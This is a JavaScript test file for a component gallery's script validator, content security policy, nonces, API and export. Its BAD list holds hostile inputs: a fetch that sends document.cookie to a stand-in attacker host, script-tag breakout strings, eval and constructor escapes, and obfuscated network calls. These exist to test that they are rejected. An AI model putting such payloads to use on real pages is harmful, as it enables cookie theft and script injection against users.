import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { okJs, doc, sandboxFor, LIMITS } from '../public/assets/shared.js';
import { toRecord } from '../scripts/lib/export.mjs';
import { handle } from '../src/app.js';
import { memStore } from '../src/memstore.js';

const GOOD = [
  '',
  "const b=document.querySelector('.btn');b.addEventListener('click',()=>b.classList.toggle('on'));",
  "let n=0;setInterval(()=>{n=(n+1)%100;document.querySelector('o').textContent='$'+n},50);",
  "requestAnimationFrame(function f(t){document.body.style.setProperty('--t',t);requestAnimationFrame(f)});",
  "// fetch is only mentioned in a comment\nel.style.top = '4px'; el.parentElement.classList.add('x');",
  "const f=e=>{e.target.open=true};", // a property named open is fine
  "class Particle{constructor(x){this.x=x}update(){this.x++}} const ps=[new Particle(1)];setInterval(()=>ps.forEach(p=>p.update()),16)",
  "document.querySelector('.box').innerHTML='<span>hi</span><p>x</p>'",
  "const k='a';const o={a:1};function g(){return this[k]}",
  "const c=document.getElementById('c'),x=c.getContext('2d');(function f(){x.fillRect(0,0,9,9);requestAnimationFrame(f)})()",
  "let n=10;while(n-->0){}",
  "if(navigator.vibrate){try{navigator.vibrate([18,40,18])}catch(e){}}", // a haptic tap is harmless
  "window.matchMedia('(prefers-reduced-motion: reduce)').matches",
  "const s='fetch and localStorage and window.open are just words here'; el.textContent=s",
];
const BAD = [
  "fetch('https://evil.example/?'+document.cookie)",
  "new XMLHttpRequest()", "new WebSocket('wss://x')", "navigator.sendBeacon('/x')", "navigator['vibrate']([1])", "navigator.clipboard.writeText('x')",
  "eval('1')", "new Function('return 1')()", "setTimeout('alert(1)',10)",
  "localStorage.setItem('a','b')", "document.cookie='a=b'",
  "window.top.location='https://x'", "parent.postMessage('x','*')", "location.href='https://x'", "window.open('https://x')",
  "window['fe'+'tch']('x')", "this['eval']('1')", "document.write('<b>')",
  "import('https://x/y.js')", "\\u0066etch('x')",
  "x='</script><script>alert(1)</script>'", "x='<!-- y'", "a.constructor.constructor('1')()",
  'x'.repeat(LIMITS.js + 1),
];

test('okJs accepts ordinary animation code and rejects network, storage, navigation and tricks', () => {
  for (const j of GOOD) assert.equal(okJs(j), true, j);
  for (const j of BAD) assert.equal(okJs(j), false, j);
});

test('doc adds a script and allows it in the CSP only for valid code', () => {
  const plain = doc('<b>x</b>', '', '');
  assert.doesNotMatch(plain, /<script|script-src/);
  const withJs = doc('<b>x</b>', '', 'document.title="a"');
  assert.match(withJs, /script-src 'unsafe-inline'/);
  assert.match(withJs, /default-src 'none'/);          // no connect-src: network stays blocked
  assert.match(withJs, /<script>document.title="a"<\/script>$/);
  assert.doesNotMatch(doc('<b>x</b>', '', "fetch('x')"), /<script|script-src/);
  assert.equal(sandboxFor({ js: 'let a=1' }), 'allow-scripts');
  assert.equal(sandboxFor({ js: "fetch('x')" }), '');
  assert.equal(sandboxFor({ js: '' }), '');
});

const KEY = 'k'.repeat(32);
const body = o => JSON.stringify({ username: 'alice', name: 'Pulse button', cat: 'Buttons', v: 40, html: '<button class="b">Go</button>', css: '.b{color:red}', license: true, ...o });
const post = (s, o) => handle(new Request('https://munari.test/api/components', { method: 'POST', headers: { 'content-type': 'application/json', 'cf-connecting-ip': '5.5.5.5' }, body: body(o) }), s, 1e12, { ALLOW_ANONYMOUS: '1', ADMIN_KEY: KEY });

test('the API stores a valid script, refuses a bad one, and the admin queue shows it', async () => {
  const s = memStore();
  const bad = await post(s, { js: "fetch('https://x')" });
  assert.equal(bad.status, 400);
  const ok = await post(s, { js: "document.querySelector('.b').onclick=()=>1" });
  assert.equal(ok.status, 201);
  const q = await handle(new Request('https://munari.test/api/admin/queue?status=pending', { headers: { authorization: 'Bearer ' + KEY, 'cf-connecting-ip': '9.9.9.9' } }), s, 1e12, { ADMIN_KEY: KEY });
  const d = await q.json();
  assert.equal(d.items.length, 1);
  assert.match(d.items[0].js, /onclick/);
  const none = await post(s, { username: 'bobby', name: 'No script', html: '<i>1</i>' });
  assert.equal(none.status, 201);
});

test('the weekly export keeps a clean script and drops a row whose script fails the check', () => {
  const row = { id: 'c' + 'a'.repeat(12), username: 'alice', name: 'Pulse', cat: 'Buttons', v: 40, html: '<b>x</b>', css: '', js: 'let a=1', created_at: 1, descr: '', tags: '' };
  assert.equal(toRecord(row).js, 'let a=1');
  assert.equal('js' in toRecord({ ...row, js: '' }), false);   // old shards stay byte-identical
  assert.equal(toRecord({ ...row, js: "fetch('x')" }), null);
});

test('the app uses the same script rules as the server', async () => {
  const app = readFileSync(new URL('../app/munari.html', import.meta.url), 'utf8');
  const blk = app.slice(app.indexOf('/*js:start*/'), app.indexOf('/*js:end*/'));
  const appOk = new Function(`${blk}; return okJs;`)();
  for (const j of [...GOOD, ...BAD]) assert.equal(appOk(j), okJs(j), j);
});

test('a refused script says why, so the author can fix it', async () => {
  const { jsProblem } = await import('../public/assets/shared.js');
  assert.match(jsProblem("fetch('x')"), /network/);
  assert.match(jsProblem("localStorage.x=1"), /storage/);
  assert.match(jsProblem("eval('1')"), /eval/);
  assert.match(jsProblem("location.href='x'"), /navigation/);
  assert.match(jsProblem("a.constructor.constructor('1')()"), /hidden browser/);
  assert.match(jsProblem("x='</script>'"), /closing script/);
  assert.equal(jsProblem("let a=1"), '');
});

test('pages let a component script run only through a fresh per-response nonce', async () => {
  const s = memStore();
  const ok = await post(s, { js: "document.querySelector('.b').onclick=()=>1" });
  assert.equal(ok.status, 201);
  const { id } = await ok.json();
  await handle(new Request('https://munari.test/api/admin/review', { method: 'POST', headers: { authorization: 'Bearer ' + KEY, 'content-type': 'application/json', 'cf-connecting-ip': '9.9.9.9' }, body: JSON.stringify({ id, action: 'approve' }) }), s, 1e12, { ADMIN_KEY: KEY });
  const get = async () => { const r = await handle(new Request('https://munari.test/', { headers: { 'cf-connecting-ip': '5.5.5.5' } }), s, 1e12); return { csp: r.headers.get('content-security-policy'), html: await r.text() }; };
  const a = await get(), b = await get();
  const nonce = /'nonce-([a-f0-9]{32})'/.exec(a.csp)?.[1];
  assert.ok(nonce, 'the policy carries a nonce');
  assert.match(a.csp, /script-src 'self' 'nonce-[a-f0-9]{32}';/);
  assert.doesNotMatch(a.csp, /script-src[^;]*unsafe-inline/);          // the page itself still refuses inline scripts
  assert.doesNotMatch(a.html, /__NONCE__/);                                                // placeholder always replaced
  assert.ok(a.html.includes('name="csp-nonce" content="' + nonce + '"'), 'client previews can read it');
  assert.ok(a.html.includes('&lt;script nonce=&quot;' + nonce + '&quot;&gt;'), 'the component script inside the preview carries the nonce');
  assert.notEqual(/'nonce-([a-f0-9]{32})'/.exec(b.csp)[1], nonce, 'a new nonce for every response');
});

test('doc() puts the page nonce on a valid script and none on a refused one', () => {
  assert.match(doc('<b>x</b>', '', 'let a=1', 'abc123'), /<script nonce="abc123">let a=1<\/script>/);
  assert.doesNotMatch(doc('<b>x</b>', '', "fetch('x')", 'abc123'), /<script/);
});
